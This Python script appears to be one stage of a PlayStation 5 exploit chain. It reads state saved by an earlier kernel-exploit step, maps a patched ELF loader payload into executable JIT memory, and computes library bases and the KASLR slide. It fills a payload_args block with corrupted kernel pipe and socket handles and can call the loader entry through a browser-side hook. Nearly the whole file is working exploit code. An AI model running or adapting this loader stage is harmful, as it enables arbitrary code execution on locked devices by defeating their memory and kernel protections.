# -*- coding: utf-8 -*-
# elfldrrun.py — 2026-12-19: build payload_args from kprep-state.json, load stock elfldr-v0.28
#   (probe757_payload.elf) into RWX jitshm via fulljit.py, patch 0x2f5 (skip payload_terminate dlsym),
#   optionally execute the 0x5f000 return-0x41414141 stub, and optionally call entry with payload_args.
#   Requires root/JIT caps (kprep757.py caps) and a page with the kprep-created fds/sockets still open.
# Usage:
#   python3 -I elfldrrun.py --prepare        # map/write image, build payload_args, readback (no call)
#   python3 -I elfldrrun.py --stub           # also call rx+0x5f000 stub (expect 0x41414141)
#   python3 -I elfldrrun.py --call           # also call elfldr entry (rx+0) with payload_args (may ENOSYS/crash on 14.10)
import json, os, struct, sys, time
sys.path.insert(0, '/tmp/v19/work')
sys.path.insert(0, '/tmp/v19/merge')
import fdlib as L
import kwalk
import fulljit

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.realpath(__file__)), '..', '..', '..'))
P = os.path.join(ROOT, 'document', 'en', 'ps5', 'src', 'poc', 'probe757_payload.elf')
if not os.path.isfile(P):
    P = os.path.join(ROOT, 'work', 'probe757_payload.elf')
if not os.path.isfile(P):
    P = os.path.join(ROOT, 'work', 'external-MotoSquid-PS5-14.00-Debug-Menu-tag-tester-tools',
                     'document', 'en', 'ps5', 'src', 'poc', 'probe757_payload.elf')
W = '/tmp/v19/work/'


def put64(b, o, v): struct.pack_into('<Q', b, o, v & 0xffffffffffffffff)
def put32(b, o, v): struct.pack_into('<I', b, o, v & 0xffffffff)


def main():
    kp = json.load(open(W + 'kprep-state.json'))
    for k in ('pipe0', 'pipe1', 'master', 'victim', 'pipe_obj', 'inp_m', 'inp_v'):
        if k not in kp:
            raise SystemExit('kprep-state.json missing %s — run kprep757.py readchain/write first' % k)
    if not kp.get('written'):
        print('WARNING: kprep writes not marked done')
    slide = int(json.load(open(W + 'boot.json'))['slide'])
    data = open(P, 'rb').read()
    ping = kwalk.real_send('zkOPing', 'the page', 20.0)
    print('page %s run %s' % (ping.get('tag'), ping.get('run')))
    g = L.gadgets()
    tg = fulljit.page_targets()
    libk_base = tg['errno'] - 0xf890
    libc_base = tg['strerror'] - 0x7b5a0
    assert libk_base & 0xfff == 0 and libc_base & 0xfff == 0
    print('libk=%#x libc=%#x slide=%#x' % (libk_base, libc_base, slide))
    sym_map = {name: (libc_base if lib else libk_base) + rva for name, (lib, rva) in fulljit.SYMS.items()}
    sym_map['ext_errno'] = tg['errno']; sym_map['ext_notify'] = tg['notify']
    img, entry_off, loads, dyn_off, dyn_size = fulljit.load_elf(data, P)
    tags = fulljit.load_dyn(img, dyn_off, dyn_size)
    symtab = tags.get(6, 0); strtab = tags.get(5, 0)
    size = len(img)
    # probe757 patches (same offsets as payload.probe757.js)
    img[0x2f5:0x2fa] = bytes.fromhex('e917000000')  # skip payload_terminate dlsym so payload_init returns
    img[0x5f000:0x5f006] = bytes.fromhex('b841414141c3')  # stub returns 0x41414141
    fd = int(L.call([(fulljit.JIT_CREATE, [0, size, 7], 'e')], 'jitshm_create(0,%#x,7)' % size)[0][0])
    assert fd >= 0
    alias = int(L.call([(fulljit.JIT_ALIAS, [fd, 3], 'e')], 'jitshm_alias')[0][0])
    assert alias >= 0
    r = L.call([(fulljit.MMAP, [0, size, 7, 1, fd, 0], 'e'), (fulljit.MMAP, [0, size, 3, 1, alias, 0], 'e')], 'mmap RX/RW')[0]
    rx, rw = r
    print('jitshm fds %d/%d; rx=%#x rw=%#x size=%#x' % (fd, alias, rx, rw, size))
    applied = fulljit.apply_relocs(img, tags, rx, symtab, strtab, sym_map)
    print('relocations: RELATIVE=%d SYM=%d other=%d unresolved=%d missing=%s' % applied)
    assert applied[3] == 0 and applied[2] == 0
    fulljit.write_chunked(rw, bytes(img))
    # verify some patched/critical bytes
    chk = [0x0, 0x2f5, 0x5f000]
    for off in chk:
        got = L.pieces(rw + off, 0x10)
        assert got == bytes(img[off:off + 0x10]), 'readback mismatch at %#x' % off
    print('image written/verified; entry=%#x' % (rx + entry_off))

    R = int(kwalk.real_send(dict(c=[], mm=[0x1000]), 'the payload_args room', 40.0)['ma'], 16)
    args = bytearray(0x200)
    kdata = (0xffffffff80ef0000 + slide) & 0xffffffffffffffff
    put64(args, 0x00, libk_base + 0x1ba50)  # getpid wrapper (probe757 stub path)
    put64(args, 0x08, R + 0x100)
    put64(args, 0x10, R + 0x120)
    put64(args, 0x18, kp['pipe_obj'])
    put64(args, 0x20, kdata)
    put64(args, 0x28, R + 0x140)
    put32(args, 0x100, kp['pipe0']); put32(args, 0x104, kp['pipe1'])
    put32(args, 0x120, kp['master']); put32(args, 0x124, kp['victim'])
    put32(args, 0x140, 0)
    L.write_mem(R, bytes(args), 'payload_args')
    rb = L.pieces(R, 0x200)
    assert rb == bytes(args), 'payload_args readback mismatch'
    print('payload_args at %#x readback OK: dlsym=%#x pipe=%d,%d socks=%d,%d kpipe=%#x kdata=%#x' % (
        R, libk_base + 0x1ba50, kp['pipe0'], kp['pipe1'], kp['master'], kp['victim'], kp['pipe_obj'], kdata))
    json.dump(dict(rx=rx, rw=rw, size=size, fd=fd, alias=alias, entry=rx + entry_off,
                   R=R, libk=libk_base, libc=libc_base, kdata=kdata), open(W + 'elfldrrun-state.json', 'w'), indent=1)

    if '--stub' in sys.argv:
        js = 'var rr = await stage_second_pass([{address: %#x, args: []}], {main:true, attach:true}); return zkOHexN(rr[0]);' % (rx + 0x5f000)
        v = L.js(js, 'call elfldr stub rx+0x5f000', 30.0)
        print('stub result:', v)

    if '--call' in sys.argv:
        js = 'var rr = await stage_second_pass([{address: %#x, args: [%#x]}], {main:true, attach:true}); return zkOHexN(rr[0]);' % (rx + entry_off, R)
        v = L.js(js, 'call elfldr entry %#x' % (rx + entry_off), 60.0)
        print('entry result:', v)
        try:
            out = L.pieces(R + 0x140, 4)
            outv = struct.unpack('<i', out)[0]
            print('payloadout raw=%s signed=%d' % (out.hex(), outv))
        except Exception as e:
            print('payloadout read failed:', e)


if __name__ == '__main__':
    main()
